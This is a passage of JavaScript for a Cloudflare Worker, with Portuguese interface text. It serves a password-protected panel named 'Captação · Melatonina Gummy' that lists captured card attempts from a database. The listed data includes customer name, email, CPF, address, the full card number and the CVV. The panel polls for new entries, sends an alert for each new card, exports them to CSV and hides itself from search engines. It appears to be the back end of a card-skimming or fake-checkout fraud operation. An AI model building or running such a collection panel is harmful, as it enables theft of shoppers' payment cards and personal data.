      .then(function(){ dados=dados.filter(function(d){return d.id!==id;}); render(); avisar('Tentativa excluída.'); })
      .catch(function(err){ btn.disabled=false; avisar(err.message||'Não foi possível excluir.'); });
  }
  var carregando=false;
  function carregar(manual){
    if(carregando) return; carregando=true;
    var b=document.getElementById('recarregar');
    if(manual && b) b.classList.add('girando');
    fetch('/captacao.json?t='+Date.now(), {cache:'no-store', credentials:'same-origin'})
      .then(function(r){ if(!r.ok) throw new Error('HTTP '+r.status); return r.json(); })
      .then(function(j){
        var antes = JSON.stringify(dados);
        var recebidos = j.itens || [];
        var ids = {}; dados.forEach(function(d){ids[d.id]=true;});
        var recentes = [];
        if(!primeiro){ recebidos.forEach(function(d){ if(!ids[d.id]){ novas[d.id]=true; recentes.push(d); } }); }
        primeiro=false;
        dados = recebidos;
        if(JSON.stringify(dados)!==antes || manual) render();
        marcarStatus(true);
        if(recentes.length){
          var soma=recentes.reduce(function(s,d){return s+(Number(d.totais&&d.totais.total)||0);},0);
          var msg = recentes.length===1 ? ('Nova tentativa de cartão: '+((recentes[0].cliente&&recentes[0].cliente.nome)||'cliente')+' · '+reais(recentes[0].totais&&recentes[0].totais.total)) : (recentes.length+' novas tentativas de cartão · '+reais(soma));
          avisar('🔔 '+msg);
          setTimeout(function(){
            Object.keys(novas).forEach(function(id){ var tr=corpo.querySelector('tr[data-id="'+id+'"]'); if(tr) tr.classList.remove('nova'); });
            novas={};
          }, 8000);
        }
      })
      .catch(function(){ marcarStatus(false, 'Sem conexão com o painel · tentando de novo em instantes'); })
      .finally(function(){ carregando=false; if(b) b.classList.remove('girando'); });
  }
  document.addEventListener('click', function(e){
    var alvo = e.target && e.target.closest ? e.target.closest('button, [data-limpar]') : null;
    if(!alvo) return;
    if(alvo.id==='recarregar'){ carregar(true); return; }
    if(alvo.id==='olho'){ cartaoVisivel=!cartaoVisivel; try{localStorage.setItem('captacao:cartao', cartaoVisivel?'visivel':'oculto');}catch(err){} render(); return; }
    if(alvo.hasAttribute('data-copiar')){ copiar(alvo.getAttribute('data-copiar'), alvo); return; }
    if(alvo.hasAttribute('data-excluir')){ excluir(alvo.getAttribute('data-excluir'), alvo.getAttribute('data-nome')||'', alvo); return; }
    if(alvo.hasAttribute('data-limpar')){ filtro=''; busca.value=''; render(); busca.focus(); return; }
  });
  busca.addEventListener('input', function(){ filtro=busca.value.trim(); render(); });
  document.addEventListener('visibilitychange', function(){ if(!document.hidden) carregar(false); });
  render(); marcarStatus(true); carregar(false);
  setInterval(function(){ if(!document.hidden) carregar(false); }, 10000);
})();
`;

function pagina(itens) {
  const dadosJson = JSON.stringify(itens).replace(/</g, "\\u003c").replace(/\u2028/g, "\\u2028").replace(/\u2029/g, "\\u2029");
  return `<!doctype html>
<html lang="pt-BR"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow"><meta name="theme-color" content="#2c1560"><title>Captação · Melatonina Gummy</title>
<noscript><meta http-equiv="refresh" content="15"></noscript>
<style>${CSS}</style></head>
<body><main>
  <div class="topo">
    <div><h1>Captação <span>· Melatonina Gummy</span></h1><p class="sub">Tentativas de cartão da Melatonina Gummy. Atualiza sozinho a cada 10 segundos.</p></div>
    <div class="acoes">
      <span class="status" id="status" role="status" aria-live="polite"><i></i><span id="status-txt">Carregando…</span></span>
      <button type="button" id="recarregar">${IC_REFRESH}<span>Atualizar agora</span></button>
      <a class="btn btn-primario" id="baixar" href="/captacao.csv" download>${IC_DOWNLOAD}<span>Baixar CSV</span></a>
    </div>
  </div>
  <section class="cards" id="cards" aria-label="Resumo"></section>
  <div class="filtros">
    <label class="busca">${IC_BUSCA}<input id="busca" type="search" placeholder="Buscar por nome, e-mail, CPF, cartão ou pedido" autocomplete="off" aria-label="Buscar tentativas"></label>
    <button type="button" id="olho" class="olho" aria-pressed="true"></button>
    <span class="dica" id="contagem"></span>
  </div>
  <div class="tabela-box">
    <table id="tabela"><thead><tr><th>Quando</th><th>Cliente</th><th>Cartão</th><th>Entrega</th><th>Pedido</th><th>Valor</th><th><span class="sr-only">Ações</span></th></tr></thead><tbody id="corpo"></tbody></table>
    <div class="vazio" id="vazio" hidden></div>
  </div>
  <p class="rodape">Dados sensíveis: o número completo e o CVV ficam visíveis aqui. Use “Ocultar cartão” antes de mostrar a tela para alguém. Sem JavaScript, a página recarrega sozinha a cada 15 s.</p>
  <div id="toast" class="toast" role="status" aria-live="polite" hidden></div>
</main>
<script>window.__CAPTACAO__ = ${dadosJson}; window.__ICONES__ = ${JSON.stringify(ICONES)};</script>
<script>${SCRIPT}</script>
</body></html>`;
}

async function excluirTentativa(request, env) {
  if (!env.SENHA_PAINEL) return json(503, { erro: "Painel sem senha configurada. Rode: npx wrangler secret put SENHA_PAINEL" });
  if (!(await autorizado(request, env.SENHA_PAINEL))) return json(401, { erro: "Acesso restrito." });
  if (request.method !== "POST") return json(405, { erro: "Método não permitido." });
  let body;
  try { body = await request.json(); } catch { return json(400, { erro: "JSON inválido." }); }
  const id = String(body?.id || "");
  if (!/^[0-9a-f-]{36}$/i.test(id)) return json(422, { erro: "Registro inválido." });
  try {
    await env.DB.prepare("DELETE FROM tentativas WHERE id = ?").bind(id).run();
  } catch {
    return json(500, { erro: "Não foi possível excluir o registro." });
  }
  return json(200, { ok: true, id });
}

async function painel(request, env, pathname) {
  if (!env.SENHA_PAINEL) {
    if (pathname === "/captacao.json") return json(503, { erro: "Painel sem senha configurada." });
    return new Response("Painel sem senha configurada. Rode: npx wrangler secret put SENHA_PAINEL", { status: 503, headers: { "Cache-Control": "no-store" } });
  }
  if (!(await autorizado(request, env.SENHA_PAINEL))) {
    if (pathname === "/captacao.json") return json(401, { erro: "Acesso restrito." });
    return new Response("Acesso restrito ao painel da Melatonina Gummy.", {
      status: 401,
      headers: { "WWW-Authenticate": 'Basic realm="Captacao Melatonina", charset="UTF-8"', "Cache-Control": "no-store" },
    });
  }
  let itens = [];
  try {
    const { results } = await env.DB.prepare("SELECT dados FROM tentativas ORDER BY criado_em DESC LIMIT 1000").all();
    itens = (results || []).map(r => { try { return JSON.parse(r.dados); } catch { return null; } }).filter(d => d && d.id);
  } catch {
    if (pathname === "/captacao.json") return json(500, { erro: "Não foi possível ler o banco desta loja." });
    return new Response("Não foi possível ler o banco desta loja.", { status: 500, headers: { "Cache-Control": "no-store" } });
  }
  if (pathname === "/captacao.csv") {
    return new Response(linhasCsv(itens), {
      headers: { "Content-Type": "text/csv; charset=utf-8", "Content-Disposition": 'attachment; filename="tentativas-melatonina.csv"', "Cache-Control": "no-store" },
    });
  }
  if (pathname === "/captacao.json") {
    return json(200, { itens, atualizadoEm: new Date().toISOString() });
  }
  return new Response(pagina(itens), {
    headers: { "Content-Type": "text/html; charset=utf-8", "Cache-Control": "no-store", "X-Robots-Tag": "noindex, nofollow" },
  });
}
